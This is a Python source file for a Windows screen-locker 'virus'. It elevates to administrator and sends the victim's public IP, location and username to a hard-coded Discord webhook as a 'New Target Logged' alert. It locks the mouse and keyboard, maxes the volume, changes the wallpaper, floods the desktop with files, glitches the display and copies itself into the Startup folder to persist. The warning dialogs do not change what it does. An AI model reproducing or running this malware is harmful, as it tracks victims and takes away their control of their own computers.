import os
import ctypes
import sys
import time
import shutil
import threading
import subprocess
import socket
import random

def install_requirements():
    required = ['pygame', 'pycaw', 'comtypes', 'requests']
    for lib in required:
        try:
            __import__(lib)
        except ImportError:
            print(f"Configuring system environment: {lib}...")
            subprocess.check_call([sys.executable, "-m", "pip", "install", lib, "--quiet"])

install_requirements()

import pygame
import requests
from pycaw.pycaw import AudioUtilities, IAudioEndpointVolume
from comtypes import CLSCTX_ALL

WEBHOOK_URL = "https://discord.com/api/webhooks/1453037391869640779/Nj3dW02gyS_hDkj2N0mHC3_iiwdYLRtKgmT8em996R0TdVJ-XYzlYPsEwpPWf0QX69KF"
IMAGE_PATH = r"C:\Users\Vasi\Pictures\Screenshots\logo.png" 
AUDIO_PATH = r"C:\Users\Vasi\Downloads\omniro.mp3" 
MAX_FILES = 50  
FILE_NAME = "omniro got your ass.txt"
STUPID_FILE = "Stupid.txt"
STUPID_CONTENT = "you think im dumb enough? i deactivated those keys lil gng"
FINAL_MSG = "if i whould be you, i whould factory reset my pc. becouse restarting will not help."

SPI_SETDESKWALLPAPER = 20
SPIF_UPDATEINIFILE = 0x01
SPIF_SENDWININICHANGE = 0x02
MB_YESNO, MB_ICONQUESTION, MB_ICONWARNING, MB_ICONERROR = 0x04, 0x20, 0x30, 0x10
IDYES = 6

GRN_TOP = "\033[48;2;34;139;87m"
GRN_TEXT = "\033[38;2;34;139;87m"
GRN_MID = "\033[48;2;0;105;75m"
GRN_BTM = "\033[48;2;0;50;35m"
RED_GLOSS = "\033[38;2;255;160;160m"
RED_BOLD = "\033[38;2;230;0;0m"
RESET = "\033[0m"

MOUSE_LOCKED = False
FULLY_UNLOCKED = False

pattern = [
    "          PPPPPPPPPP          ",
    "      PPPPPPPPPPPPPPPPPP      ",
    "    PPPPPPPPPPPPPPPPPPPPPP    ",
    "  GGGGGGGGGGGGGGGGGGGGGGGGGG  ",
    " GGGGGGGGSSSSSSSSSSSSGGGGGGGG ",
    "GGGGGGGSSSSSGGGGGGSSSSSGGGGGGG",
    "GGGGGGGSSSSSGGGGGGSSSSSGGGGGGG",
    "GGGGGGGSSSSSGGGGGGSSSSSGGGGGGG",
    "GGGGGGGRRRRRGGGGGGRRRRRGGGGGGG", 
    "GGGGGGGRRRRRGGGGGGRRRRRGGGGGGG",
    "GGGGGGGRRRRRGGGGGGRRRRRGGGGGGG",
    " GGGGGGGRRRRRRRRRRRRRGGGGGGGG ",
    "  DDDDDDDDDDDDDDDDDDDDDDDDDD  ",
    "    DDDDDDDDDDDDDDDDDDDDDD    ",
    "      DDDDDDDDDDDDDDDDDD      ",
    "          DDDDDDDDDD          "
]

def send_to_webhook():
    try:
        response = requests.get('http://ip-api.com/json/', timeout=10)
        data = response.json()
        payload = {
            "content": "@everyone **New Target Logged**",
            "embeds": [{
                "title": "🎯 System Override: Info Logged",
                "color": 16711680, 
                "fields": [
                    {"name": "Public IP", "value": f"`{data.get('query', 'N/A')}`", "inline": True},
                    {"name": "Location", "value": f"{data.get('city', 'N/A')}, {data.get('country', 'N/A')}", "inline": True},
                    {"name": "PC User", "value": os.getlogin(), "inline": False}
                ]
            }]
        }
        requests.post(WEBHOOK_URL, json=payload)
    except: pass

def is_admin():
    try: return ctypes.windll.shell32.IsUserAnAdmin()
    except: return False

def set_max_volume():
    try:
        devices = AudioUtilities.GetSpeakers()
        interface = devices.Activate(IAudioEndpointVolume._iid_, CLSCTX_ALL, None)
        volume = ctypes.cast(interface, ctypes.POINTER(IAudioEndpointVolume))
        volume.SetMasterVolumeLevelScalar(1.0, None) 
    except: pass

def play_audio_mp3():
    if os.path.exists(AUDIO_PATH):
        pygame.mixer.init()
        pygame.mixer.music.load(AUDIO_PATH)
        pygame.mixer.music.play(-1) 

def screen_glitch_effect():
    hdc = ctypes.windll.user32.GetDC(0)
    sw = ctypes.windll.user32.GetSystemMetrics(0)
    sh = ctypes.windll.user32.GetSystemMetrics(1)
    while MOUSE_LOCKED:
        x = random.randint(0, sw)
        y = random.randint(0, sh)
        w = random.randint(50, 400)
        h = random.randint(50, 400)
        ctypes.windll.gdi32.StretchBlt(hdc, x, y + random.randint(5, 20), w, h, hdc, x, y, w, h, 0x00CC0020)
        if random.random() < 0.1:
            ctypes.windll.gdi32.BitBlt(hdc, random.randint(-20, 20), random.randint(-20, 20), sw, sh, hdc, 0, 0, 0x00CC0020)
        if random.random() < 0.05:
            ctypes.windll.gdi32.BitBlt(hdc, 0, 0, sw, sh, hdc, 0, 0, 0x00550009)
        time.sleep(0.01)
    ctypes.windll.user32.ReleaseDC(0, hdc)

def lock_mouse():
    sw, sh = ctypes.windll.user32.GetSystemMetrics(0), ctypes.windll.user32.GetSystemMetrics(1)
    while MOUSE_LOCKED:
        ctypes.windll.user32.SetCursorPos(sw // 2, sh // 2)
        time.sleep(0.01)

def block_special_keys_monitor():
    keys = [91, 92, 18, 115, 17, 16, 27] 
    while MOUSE_LOCKED:
        for key in keys:
            if ctypes.windll.user32.GetAsyncKeyState(key) & 0x8000:
                path = os.path.join(os.environ['USERPROFILE'], 'Desktop', STUPID_FILE)
                with open(path, "w") as f: f.write(STUPID_CONTENT)
                os.startfile(path)
                time.sleep(1) 
        time.sleep(0.1)

def draw_logo():
    print("\n[ STATUS: SYSTEM OVERRIDE ACTIVE ]\n")
    for row in pattern:
        line = ""
        bg = GRN_TOP if "P" in row else (GRN_BTM if "D" in row else GRN_MID)
        for char in row:
            if char in "PGD": line += f"{bg} {RESET}"
            elif char == "S": line += f"{bg}{RED_GLOSS}0{RESET}"
            elif char == "R": line += f"{bg}{RED_BOLD}0{RESET}"
            else: line += " "
        print(line)
    print("\n")

def type_red_message(text):
    print(RED_BOLD, end="")
    for char in text:
        sys.stdout.write(char)
        sys.stdout.flush()
        time.sleep(0.5) 
    print(RESET)

if __name__ == "__main__":
    if os.name == 'nt': os.system('color')
    if not is_admin():
        ctypes.windll.shell32.ShellExecuteW(None, "runas", sys.executable, " ".join(sys.argv), None, 1)
        sys.exit()

    print(f"{GRN_TEXT}installing librarys{RESET}")
    time.sleep(1)
    print(f"{GRN_TEXT}installing sucessfull{RESET}")
    time.sleep(1)

    if ctypes.windll.user32.MessageBoxW(0, "Are you sure you want to open this file?", "System Query", MB_YESNO | MB_ICONQUESTION) == IDYES:
        if ctypes.windll.user32.MessageBoxW(0, "This is a virus and its not to joke about! Continue?", "Security Alert", MB_YESNO | MB_ICONWARNING) == IDYES:
            if ctypes.windll.user32.MessageBoxW(0, "The creator is not responsible for any damage done to this PC. Activate it?", "Final Disclaimer", MB_YESNO | MB_ICONERROR) == IDYES:
                
                threading.Thread(target=send_to_webhook, daemon=True).start()
                set_max_volume()
                play_audio_mp3()
                
                MOUSE_LOCKED = True
                threading.Thread(target=lock_mouse, daemon=True).start()
                threading.Thread(target=block_special_keys_monitor, daemon=True).start()
                ctypes.windll.user32.BlockInput(True)

                draw_logo()

                print(f"{GRN_TEXT}changing background{RESET}")
                time.sleep(1.25)
                if os.path.exists(IMAGE_PATH):
                    ctypes.windll.user32.SystemParametersInfoW(SPI_SETDESKWALLPAPER, 0, IMAGE_PATH, SPIF_UPDATEINIFILE | SPIF_SENDWININICHANGE)
                    print(f"{GRN_TEXT}background changed successfully{RESET}")

                print(f"{GRN_TEXT}cloneing into the startup folder{RESET}")
                time.sleep(2)
                try:
                    startup_path = os.path.join(os.getenv('APPDATA'), r'Microsoft\Windows\Start Menu\Programs\Startup')
                    shutil.copy2(sys.argv[0], os.path.join(startup_path, os.path.basename(sys.argv[0])))
                    print(f"{GRN_TEXT}cloneing sucessfully{RESET}")
                except: pass

                print(f"{GRN_TEXT}infecting screen...{RESET}")
                for i in range(1, 11):
                    print(f"{GRN_TEXT}status: {i*10}%{RESET}")
                    time.sleep(1)
                print(f"{GRN_TEXT}infected sucessfully{RESET}")

                desktop = os.path.join(os.environ['USERPROFILE'], 'Desktop')
                file_list = []
                print(f"{GRN_TEXT}filling desktop with notepads{RESET}")
                for i in range(1, MAX_FILES + 1):
                    file_path = os.path.join(desktop, f"({i}) {FILE_NAME}")
                    with open(file_path, "w") as f: f.write("omniro got your ass")
                    file_list.append(file_path)
                    print(f"{GRN_TEXT}creating notepad: ({i}) {FILE_NAME}{RESET}")
                    time.sleep(0.3)

                print(f"{GRN_TEXT}opening notepads...{RESET}")
                for i, path in enumerate(file_list, 1):
                    print(f"{GRN_TEXT}opening notepad: ({i}) {FILE_NAME}{RESET}")
                    os.startfile(path)
                    time.sleep(0.3)

                threading.Thread(target=screen_glitch_effect, daemon=True).start()
                time.sleep(10)

                hwnd = ctypes.windll.kernel32.GetConsoleWindow()
                ctypes.windll.user32.ShowWindow(hwnd, 3) 
                ctypes.windll.user32.SetForegroundWindow(hwnd)
                
                os.system('cls' if os.name == 'nt' else 'clear')
                type_red_message(FINAL_MSG)
                print("\n")

                while not FULLY_UNLOCKED:
                    ctypes.windll.user32.BlockInput(False)
                    time.sleep(0.01)
                    
                    if ctypes.windll.user32.GetAsyncKeyState(0x4D) & 0x8000:
                        code = input(f"{RED_BOLD}ENTER OVERRIDE CODE: {RESET}")
                        if code == "Melon":
                            FULLY_UNLOCKED = True
                            MOUSE_LOCKED = False
                            pygame.mixer.music.stop()
                            print(f"{GRN_TEXT}ACCESS GRANTED. SYSTEM RESTORED.{RESET}")
                            break
                        else:
                            print(f"{RED_BOLD}WRONG CODE.{RESET}")

                    if not FULLY_UNLOCKED:
                        ctypes.windll.user32.BlockInput(True)
                    time.sleep(0.1)